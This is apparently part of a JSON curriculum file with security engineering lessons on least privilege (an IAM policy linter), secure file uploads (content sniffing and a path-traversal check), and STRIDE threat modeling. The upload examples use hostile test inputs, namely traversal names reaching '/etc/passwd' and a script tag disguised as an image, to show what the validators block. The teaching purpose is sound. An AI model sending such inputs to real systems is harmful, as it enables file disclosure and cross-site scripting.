        "code": "import json\n\npolicy = json.loads(\"\"\"\n{\"Statement\": [\n  {\"Effect\": \"Allow\", \"Action\": [\"s3:GetObject\"], \"Resource\": \"arn:aws:s3:::reports/*\"},\n  {\"Effect\": \"Allow\", \"Action\": \"s3:*\", \"Resource\": \"*\"},\n  {\"Effect\": \"Allow\", \"Action\": [\"dynamodb:Query\", \"iam:PassRole\"], \"Resource\": \"arn:aws:dynamodb:*:*:table/orders\"}\n]}\n\"\"\")\n\ndef as_list(value):\n    return value if isinstance(value, list) else [value]\n\ndef findings(doc):\n    problems = []\n    for index, statement in enumerate(doc[\"Statement\"]):\n        if statement[\"Effect\"] != \"Allow\":\n            continue\n        for action in as_list(statement[\"Action\"]):\n            if action == \"*\" or action.endswith(\":*\"):\n                problems.append(f\"statement {index}: wildcard action {action}\")\n            if action == \"iam:PassRole\":\n                problems.append(f\"statement {index}: privilege escalation risk {action}\")\n        if \"*\" in as_list(statement[\"Resource\"]):\n            problems.append(f\"statement {index}: resource is *\")\n    return problems\n\nfor line in findings(policy):\n    print(line)\nraise SystemExit(1 if findings(policy) else 0)",
        "language": "python",
        "explanation": "Runs on a sample policy and prints three findings, then exits non-zero so a CI job would fail: a wildcard action, a wildcard resource, and iam:PassRole, which can enable privilege escalation. The tool is a simplified illustration of the idea; real policy analysers also understand conditions, NotAction and service-specific risk."
      }
    ],
    "howItWorks": "Each access request is checked as: who is asking (**authentication** gives the principal), what do they want (action plus resource), and what do the rules say (**authorisation**). The engine gathers every applicable rule, applies explicit denies first, then looks for an allow, and otherwise refuses. Building least privilege is an iterative loop:\n1. List what the integration must do, in plain verbs and resources.\n2. Create a dedicated identity per service or integration, never a shared one.\n3. Grant exactly those permissions, scoped by resource and conditions.\n4. Run it and fix denied errors by adding the minimum, not by switching to admin.\n5. Review usage data later and remove unused permissions.",
    "whyItExists": "Credentials leak and code has bugs, so the useful question is how bad the day is when that happens. Narrow permissions turn a breach of one integration into a contained incident instead of a breach of the whole account.",
    "whenToUse": "For every service account, API key, cloud role, database user and human role you create or are given, from day one. It matters most for integrations that run unattended, hold long-lived keys or touch customer data in someone else's environment.",
    "whenNotToUse": "Do not hand-craft hundreds of tiny per-user rules when a handful of roles would do; that becomes unmanageable and people route around it (see role-based access control). In throwaway local development a broad role is acceptable, but never copy it into production.",
    "commonMistakes": [
      "Using one admin key for everything because it is the fastest way to a working demo.",
      "Granting wildcards on actions or resources and planning to tighten later, then never doing it.",
      "Sharing a single credential between several services or people, so you cannot revoke or audit one.",
      "Forgetting permissions that manage permissions (creating roles, attaching policies, passing roles) are effectively admin.",
      "Never expiring or rotating tokens, and never removing access after a project or contractor ends."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Explain deny by default, blast radius and scope in your own words, then classify these as too broad or fine: a read-only DB user for a dashboard, a cloud role with s3:* on *, an API key with orders:read."
      },
      {
        "difficulty": "Medium",
        "prompt": "Extend the policy checker to support a condition such as a required tenant ID match, and write six test cases including a deny that overrides an allow."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: define the permissions for a nightly sync that reads customer orders from the customer's API and writes to a single table in your reporting database. Write the database GRANT statements and a scoped API key request, and list what it must not be able to do."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: take a broad policy and your lint tool, then craft three policies that pass the linter but are still dangerous (for example a long list of individually broad actions, or wildcard resources hidden in a string). Improve the linter and note what static checks cannot catch."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page access request document for a customer: each permission your integration needs, why, scope, duration, how you will store the credential, who can revoke it and how you will review unused access."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is the principle of least privilege and why does it matter?",
        "answer": "Give each identity the minimum access needed for its job, on the minimum resources, for the minimum time. It matters because credentials leak and software has bugs, so narrow permissions limit the blast radius."
      },
      {
        "question": "How do you work out the minimum permissions for a new integration?",
        "answer": "List what it must do, create a dedicated identity, start with no access and add permissions as denied-access errors appear. Prefer resource-scoped grants, then check access reports later to remove permissions never used."
      },
      {
        "question": "The customer insists on giving you an admin account for the pilot. What do you do?",
        "answer": "I explain the risk in business terms and propose a narrow role I will write down for them, since it protects them as much as me. If they still insist on temporary broad access, I get it time-boxed, record it, use it only to set up, and switch to the scoped identity before real data flows."
      },
      {
        "question": "Why is a role that can create or attach policies dangerous?",
        "answer": "It can grant itself or others more access, so effectively it has every permission. Permissions that manage identities and permissions (creating roles, attaching policies, passing roles to services) must be treated as admin-level and granted very rarely, ideally with approval."
      },
      {
        "question": "Long-lived API keys versus short-lived tokens: how do you choose?",
        "answer": "Short-lived, automatically issued credentials (role assumption, OAuth access tokens) are safer because a leak expires quickly and nobody stores a secret."
      },
      {
        "question": "How would you detect permission creep over time?",
        "answer": "Review access on a schedule, use the platform's last-used or access-analysis reports to find unused grants, and lint policies in CI to block new wildcards."
      }
    ],
    "relatedTopics": [
      "aws-iam",
      "role-based-access-control",
      "secret-rotation",
      "authentication-vs-authorization"
    ],
    "keywords": [
      "least privilege",
      "IAM",
      "scopes",
      "blast radius",
      "deny by default",
      "service account",
      "privilege escalation"
    ]
  },
  {
    "id": "secure-file-handling",
    "title": "Secure file handling",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): treat uploaded files as hostile, from name, type and size to storage and how you serve them back.",
    "explanation": "A file upload is **untrusted input** with extra moving parts: a name, a declared type, a size and a body, and every one of them can be forged by the sender. The common attacks: giant files that exhaust disk or memory (**denial of service**), a name like `../../app/config` that writes outside the intended folder (**path traversal**), an HTML or script file disguised as an image that runs in a victim's browser (**stored XSS**), malware passed on to other users, and archives that expand hugely (**zip bombs**) or carry traversal paths (**zip slip**).\n\nThe rules, each closing one hole:\n- **Limit** size and count, enforce it while streaming and reject early, before you read it all into memory.\n- **Identify the type by content**: check the first bytes (**magic bytes**, such as `%PDF` or the PNG signature) against an allow-list of types you actually accept. The extension and the `Content-Type` header are claims by the client, not facts.\n- **Never use the client's name** for the storage path. Generate your own (a random UUID) and keep the original only as display text after sanitising.\n- **Store safely**: outside the web root or in object storage, with no execute permission, ideally in a separate domain or bucket from your app.\n- **Serve safely**: set your own `Content-Type`, add `X-Content-Type-Options: nosniff` and `Content-Disposition: attachment` for downloads, so the browser does not render it as a page.\n- **Scan** for malware when files are shared between users, and process risky formats in a sandbox.\n\n**What actually goes wrong in production**\n- *Path traversal*: `join(uploadDir, req.name)` lets `../../etc/x` escape. Never put user input in a path; if you must, resolve it and check the result still starts with the base directory (second example).\n- *Disguised content*: an attacker uploads `avatar.png` that is really HTML, and your app serves it inline from your domain, running script with your cookies. Detect by content, force download or correct type with nosniff, and host user files on a separate domain.",
    "analogy": "A mailroom that opens every parcel at a checkpoint, throws away the sender's label and puts its own, and keeps the parcels in a separate room away from the offices.",
    "examples": [
      {
        "title": "Validate an upload by size and content, and generate your own name",
        "code": "const { randomUUID } = require(\"node:crypto\");\nconst MAX_BYTES = 5 * 1024 * 1024;\nconst SIGNATURES = [\n  { type: \"png\", ext: \".png\", bytes: [0x89, 0x50, 0x4e, 0x47] },\n  { type: \"pdf\", ext: \".pdf\", bytes: [0x25, 0x50, 0x44, 0x46] },\n];\n\nfunction acceptUpload(buffer, clientName) {\n  if (buffer.length === 0 || buffer.length > MAX_BYTES) throw new Error(\"File size not allowed\");\n  const found = SIGNATURES.find((sig) => sig.bytes.every((byte, i) => buffer[i] === byte));\n  if (!found) throw new Error(\"Unsupported file type: content does not match an allowed format\");\n  return { storedName: randomUUID() + found.ext, type: found.type, displayName: clientName.replace(/[^\\w. -]/g, \"_\") };\n}\n\nconst png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);\nconsole.log(acceptUpload(png, \"../../etc/pic.png\"));\ntry {\n  acceptUpload(Buffer.from(\"<script>alert(1)</script>\"), \"cute.png\");\n} catch (error) {\n  console.log(\"rejected:\", error.message);\n}",
        "explanation": "A real PNG header is accepted and given a random stored name, with the client's name sanitised for display only. HTML pretending to be cute.png is rejected because its first bytes do not match any allowed signature.",
        "walkthrough": [
          {
            "code": "const MAX_BYTES = 5 * 1024 * 1024;",
            "explanation": "A hard upper bound on size."
          },
          {
            "code": "const SIGNATURES = [\n  { type: \"png\", ext: \".png\", bytes: [0x89, 0x50, 0x4e, 0x47] },\n];",
            "explanation": "The allow-list: only these formats are accepted, each identified by its leading bytes, with the extension we choose to store it under."
          },
          {
            "code": "if (buffer.length === 0 || buffer.length > MAX_BYTES) throw new Error(\"File size not allowed\");",
            "explanation": "Reject empty and oversized files first, the cheapest check."
          },
          {
            "code": "return { storedName: randomUUID() + found.ext, type: found.type, displayName: clientName.replace(/[^\\w. -]/g, \"_\") };",
            "explanation": "The stored name is random with an extension we picked."
          }
        ]
      },
      {
        "title": "Path traversal: vulnerable join versus a checked resolve (path logic only, no files written)",
        "code": "const path = require(\"node:path\");\nconst BASE = path.resolve(\"/srv/uploads\");\n\nfunction vulnerablePath(name) {\n  return path.join(BASE, name);\n}\n\nfunction safePath(name) {\n  const full = path.resolve(BASE, name);\n  if (!full.startsWith(BASE + path.sep)) throw new Error(\"Path escapes upload directory\");\n  return full;\n}\n\nfor (const name of [\"report.pdf\", \"../../etc/passwd\", \"/etc/passwd\"]) {\n  console.log(\"vulnerable:\", vulnerablePath(name));\n  try {\n    console.log(\"safe:      \", safePath(name));\n  } catch (error) {\n    console.log(\"safe:      \", \"blocked -\", error.message);\n  }\n}",
        "explanation": "For ../../etc/passwd the vulnerable join resolves to /etc/passwd, outside the upload folder. The safe version resolves the path and requires it to start with the base directory plus a separator."
      }
    ],
    "howItWorks": "A safe upload pipeline is a series of gates, cheapest first:\n1. **Edge limits** at the proxy, then stream with a running byte count and abort past the limit.\n2. **Sniff content** against the allow-list; reject anything else.\n3. **Process in isolation** if parsing (resource limits, no network).\n4. **Store under a generated name** in private storage, with owner, original name and type in the database.\n5. **Serve** through your code or signed URLs with a fixed Content-Type, nosniff and attachment disposition, after an authorisation check.",
    "whyItExists": "Uploads are one of the few places where strangers hand your server arbitrary bytes and names, and file systems, archives and browsers have behaviours attackers know how to abuse. A few cheap gates remove most of the risk.",
    "whenToUse": "Whenever your system accepts a file from a user, partner or another system: document ingestion, profile images, CSV imports, email attachments, archives, and files fetched from a URL. Apply the same rules to files from internal tools, since a compromised upstream is a common route in.",
    "whenNotToUse": "Deep scanning and sandboxing of every file is overkill for a trusted internal batch where you control both ends and the formats; basic limits and name handling still apply. If you can avoid accepting files at all (accept structured JSON or pre-signed uploads straight to object storage), do that.",
    "commonMistakes": [
      "Trusting the file extension or the Content-Type header instead of checking the content.",
      "Using the client-supplied file name in a path, which allows traversal and overwrites.",
      "Saving uploads inside the web root so they can be requested and executed or rendered.",
      "Serving user files inline from the main domain without nosniff, giving stored XSS with your cookies.",
      "Extracting archives without limits on total size, entry count, and path checks for each entry."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "List five things an attacker controls in a file upload and name the attack each enables."
      },
      {
        "difficulty": "Medium",
        "prompt": "Add a third format (JPEG, starting FF D8 FF) and a ZIP signature to the validator, and write tests that include an empty file, an exactly-at-limit file and a file with the right extension but wrong content."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a small upload service using Node's http module that streams to a temp file with a byte limit, validates by content, stores under a UUID in a folder outside the served directory, and lets only the uploader download it with nosniff and attachment headers."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: try traversal names (../, absolute paths, encoded %2e%2e, backslashes on Windows), a polyglot file, an oversized stream and a deeply nested archive, against your service. Record which gates stopped each and fix the ones that did not."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page upload security checklist and README section for your service: accepted types and limits, naming and storage rules, serving headers, scanning approach, what is logged and how rejections look to the user."
      }
    ],
    "interviewQuestions": [
      {
        "question": "Why is checking the file extension not enough?",
        "answer": "The extension is part of a name the client chooses, so an attacker can call an HTML or executable file photo.png. You need to verify the content, for example magic bytes against an allow-list, and decide the stored extension yourself."
      },
      {
        "question": "How do you prevent path traversal on upload?",
        "answer": "Do not use the client's name in the path at all: generate a random name and store the original as metadata. If a user-supplied path segment is unavoidable, resolve it against the base directory and verify the result stays inside, comparing with a trailing separator so sibling directories do not match."
      },
      {
        "question": "A customer wants to upload zip files of documents. What risks do you handle?",
        "answer": "Zip bombs and zip slip, plus the contents themselves. I cap compressed and total uncompressed size and entry count, check each entry's resolved path stays in the extraction directory, ignore symlinks, validate each extracted file like any other upload, and extract in an isolated worker with time and memory limits."
      },
      {
        "question": "Where should uploaded files be stored and how should they be served?",
        "answer": "In private object storage or a directory outside the web root with no execute permission, under generated names. Serve them through an authorisation check or short-lived signed URLs, with a fixed Content-Type, nosniff and attachment disposition, ideally from a separate domain so any script in a file cannot reach your app's cookies."
      },
      {
        "question": "How do you handle a malware scanning requirement without slowing uploads?",
        "answer": "Accept the file into a quarantine area, return that it is processing, scan asynchronously with a scanner such as ClamAV or a cloud service, and only mark it available when the scan passes."
      },
      {
        "question": "Your document parser crashes on a customer file in production. What do you do?",
        "answer": "Treat it as a possible hostile or malformed input first: capture the file safely, reproduce in a sandbox, and check for resource limits or unsafe parsing."
      }
    ],
    "relatedTopics": [
      "file-uploads-and-downloads",
      "cross-site-scripting",
      "owasp-top-10",
      "secure-api-design"
    ],
    "keywords": [
      "file upload",
      "magic bytes",
      "path traversal",
      "zip slip",
      "nosniff",
      "content-disposition",
      "malware scanning"
    ]
  },
  {
    "id": "threat-modeling",
    "title": "Threat modeling",
    "level": "advanced",
    "description": "Phase 7 (Security engineering): think through who would attack your system, how, and what to do about it before and while building it.",
    "explanation": "**Threat modeling** is a short, structured conversation about security during design, aimed at finding problems while they are cheap to fix. It is not a tool or a report; it is the habit of asking four questions: What are we building? What can go wrong? What will we do about it? Did we do a good enough job? A **threat** is something bad that could happen to an asset; a **vulnerability** is a weakness that allows it; **risk** is the likelihood times the impact.\n\nStep 1, **model the system**. Draw the components (browser, API, database, queue, third-party vendors), the **data flows** between them and the **trust boundaries**: lines where data moves between zones with different levels of trust, such as internet to your API, your network to a customer's network, or your code to an LLM vendor. Bugs concentrate at boundaries, so each crossing flow is where you look hardest. Also list **assets**: what an attacker would want (customer data, credentials, the ability to act as a user, uptime).\n\nStep 2, **find threats** with a checklist so you do not rely on imagination. **STRIDE** gives six categories to ask of every element and flow: **S**poofing (pretending to be someone), **T**ampering (changing data), **R**epudiation (denying an action with no proof), **I**nformation disclosure (reading what you should not), **D**enial of service (making it unavailable), **E**levation of privilege (gaining rights you were not given).\n\nStep 3, **decide and record**. For each threat **mitigate** (add a control), **eliminate** (remove the feature or data), **transfer** (someone else owns it) or **accept** (known, owned, written down). Rank by risk, and record each decision in a **threat register** with an owner and status. Then check: turn mitigations into tests and revisit when the design changes.\n\n**What actually goes wrong in production**\n- *Model done once and forgotten*: a year later the system has a webhook, a vendor and an admin console that no model covers. Review at each significant change and when the architecture diagram changes.\n- *Only external attackers considered*: the real incident is a misused admin account, a departing contractor or a customer's own user seeing another tenant's data. Include insiders, other tenants and honest mistakes.",
    "analogy": "Walking through a building before the doors are fitted, asking at each entrance who might try to get in, how, and what lock is worth buying for each door.",
    "examples": [
      {
        "title": "Turn data flows into STRIDE questions (a worksheet generator)",
        "code": "flows = [\n    {\"name\": \"browser -> api\", \"crosses_boundary\": True, \"carries\": \"session cookie\"},\n    {\"name\": \"api -> database\", \"crosses_boundary\": False, \"carries\": \"customer rows\"},\n    {\"name\": \"api -> llm vendor\", \"crosses_boundary\": True, \"carries\": \"prompt with PII\"},\n]\nSTRIDE = {\n    \"Spoofing\": \"Can someone pretend to be the sender?\",\n    \"Tampering\": \"Can the data be changed in transit or at rest?\",\n    \"Repudiation\": \"Could a party deny doing it, with no log to prove otherwise?\",\n    \"Information disclosure\": \"Can someone read data they should not?\",\n    \"Denial of service\": \"Can someone make it unavailable?\",\n    \"Elevation of privilege\": \"Can someone gain rights they were not given?\",\n}\n\nfor flow in flows:\n    if not flow[\"crosses_boundary\"]:\n        continue\n    print(f\"[{flow['name']}] carries {flow['carries']}\")\n    for category, question in STRIDE.items():\n        print(f\"  {category}: {question}\")",
        "language": "python",
        "explanation": "Prints the six STRIDE questions for each flow that crosses a boundary (browser to API, API to LLM vendor) and skips the internal one.",
        "walkthrough": [
          {
            "code": "flows = [{\"name\": \"api -> llm vendor\", \"crosses_boundary\": True, \"carries\": \"prompt with PII\"}]",
            "explanation": "Each data flow records what moves, where, and whether it crosses a trust boundary."
          },
          {
            "code": "STRIDE = {\"Spoofing\": \"Can someone pretend to be the sender?\"}",
            "explanation": "The checklist is a mapping from category to a plain question."
          },
          {
            "code": "for flow in flows:\n    if not flow[\"crosses_boundary\"]:\n        continue",
            "explanation": "Focus first on flows crossing a boundary, where trust changes."
          },
          {
            "code": "for category, question in STRIDE.items():\n    print(f\"  {category}: {question}\")",
            "explanation": "Ask every STRIDE question of that flow."
          }
        ]
      },
      {
        "title": "A release gate on the threat register (failure case: unmitigated high risk)",
        "code": "import sys\n\nregister = [\n    {\"id\": \"T1\", \"threat\": \"Stolen session cookie replayed\", \"risk\": \"high\", \"mitigation\": \"HttpOnly, short expiry\", \"owner\": \"web team\"},\n    {\"id\": \"T2\", \"threat\": \"PII in prompts retained by vendor\", \"risk\": \"high\", \"mitigation\": \"\", \"owner\": \"\"},\n    {\"id\": \"T3\", \"threat\": \"Verbose errors leak stack traces\", \"risk\": \"low\", \"mitigation\": \"\", \"owner\": \"\"},\n]\n\ndef gate(entries):\n    failures = []\n    for entry in entries:\n        if entry[\"risk\"] == \"high\" and not (entry[\"mitigation\"] and entry[\"owner\"]):\n            failures.append(f\"{entry['id']} {entry['threat']}: high risk without mitigation and owner\")\n    return failures\n\nproblems = gate(register)\nfor line in problems:\n    print(\"BLOCKED\", line)\nprint(\"accepted risks to record:\", [e[\"id\"] for e in register if e[\"risk\"] != \"high\" and not e[\"mitigation\"]])\nsys.exit(1 if problems else 0)",
        "language": "python",
        "explanation": "T2 is high risk with no mitigation and no owner, so the gate prints BLOCKED and exits with status 1, which would fail a CI check."
      }
    ],
    "howItWorks": "A working session for a small system takes 30 to 90 minutes with the people who built it.\n1. Draw components, stores, flows, trust boundaries and entry points; list assets and likely attackers (outsiders, other tenants, insiders, compromised vendors).\n2. Walk each boundary-crossing flow and each store with STRIDE and rate each threat high, medium or low by likelihood and impact.\n3. Choose a response, assign an owner, create tickets, and write the register. Turn mitigations into tests and schedule the next review.",
    "whyItExists": "Fixing a design flaw after launch can mean rewriting an integration, while spotting it at the whiteboard costs an hour. Teams also tend to test the cases they thought of, and a checklist and a diagram reveal the ones they did not.",
    "whenToUse": "At the start of any integration or feature that handles sensitive data, adds a new trust boundary (new vendor, new network, new tenant model, new AI capability), or exposes something to the internet.",
    "whenNotToUse": "A heavyweight modelling workshop for a throwaway script or a tiny internal change is waste; a five-minute check of who can reach it and what it can touch is enough. Threat modelling also does not replace testing, code review or penetration testing; it finds design-level problems, not coding bugs.",
    "commonMistakes": [
      "Doing it once at kickoff and never updating it when the architecture changes.",
      "Skipping the diagram and trust boundaries, then listing generic threats that do not fit the system.",
      "Considering only external attackers and ignoring insiders, other tenants, vendors and honest mistakes.",
      "Producing a long list with no ranking, owners or deadlines, so nothing gets fixed.",
      "Treating it as the security team's job, instead of a session with the engineers who know the system."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "For a simple app (login, orders, admin page), draw the components and mark where the trust boundaries are."
      },
      {
        "difficulty": "Medium",
        "prompt": "Extend the worksheet script so it also reads a list of data stores and prints STRIDE questions for them, and add a likelihood and impact field that computes a risk rating from them."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: threat model a webhook receiver that takes events from a customer's CRM, stores them and calls an LLM to summarise. Produce the diagram, at least eight threats across STRIDE and the AI-specific ones, and a register with owners."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: take your own model and role-play three attackers (a malicious tenant, a stolen contractor laptop, a poisoned document sent to the LLM). Find threats your first pass missed, implement one mitigation, and write a test that fails without it."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page decision record for the system: diagram, assets, ranked threats, chosen responses, accepted risks with owners, the trigger for the next review, and a release gate rule like the one in the example."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is threat modeling and when do you do it?",
        "answer": "A structured way to find security problems in a design by drawing the system, marking trust boundaries and asking what can go wrong at each. I do it at design time for anything that handles sensitive data or adds a new boundary, then refresh it when the design changes."
      },
      {
        "question": "Explain STRIDE with one example each.",
        "answer": "Spoofing: forged webhook. Tampering: edited order amount. Repudiation: no audit log. Information disclosure: error leaks tenant data. Denial of service: unbounded upload. Elevation of privilege: admin endpoint checked only in the UI."
      },
      {
        "question": "What is a trust boundary and why does it matter?",
        "answer": "A trust boundary is where data or control passes between zones with different trust levels, such as the internet and your API, or your service and a customer's network."
      },
      {
        "question": "You have one hour with a customer's team to threat model an integration. How do you run it?",
        "answer": "Pick a small room that includes engineers and someone from the customer's security side. Spend ten minutes drawing flows and boundaries, twenty on STRIDE over boundary crossings, ten ranking, and the rest assigning owners and next steps."
      },
      {
        "question": "How do you handle a threat that is too expensive to fix before launch?",
        "answer": "Make it an explicit, recorded decision: state the risk, add cheap compensating controls such as monitoring or limits, name the owner who accepted it, and set a date to revisit."
      },
      {
        "question": "How is threat modeling different for an LLM-based feature?",
        "answer": "The usual flows and boundaries still apply, but model output and retrieved documents are untrusted input that can contain instructions (prompt injection), the model may be given tools that can act, and prompts can leak data to a vendor."
      }
    ],
    "relatedTopics": [
      "owasp-top-10",
      "architecture-reviews",
      "secure-api-design",
      "tenant-isolation"
    ],
    "keywords": [
      "STRIDE",
      "trust boundary",
      "threat model",
      "risk register",
      "attack surface",
      "data flow diagram"
    ]
  }
];
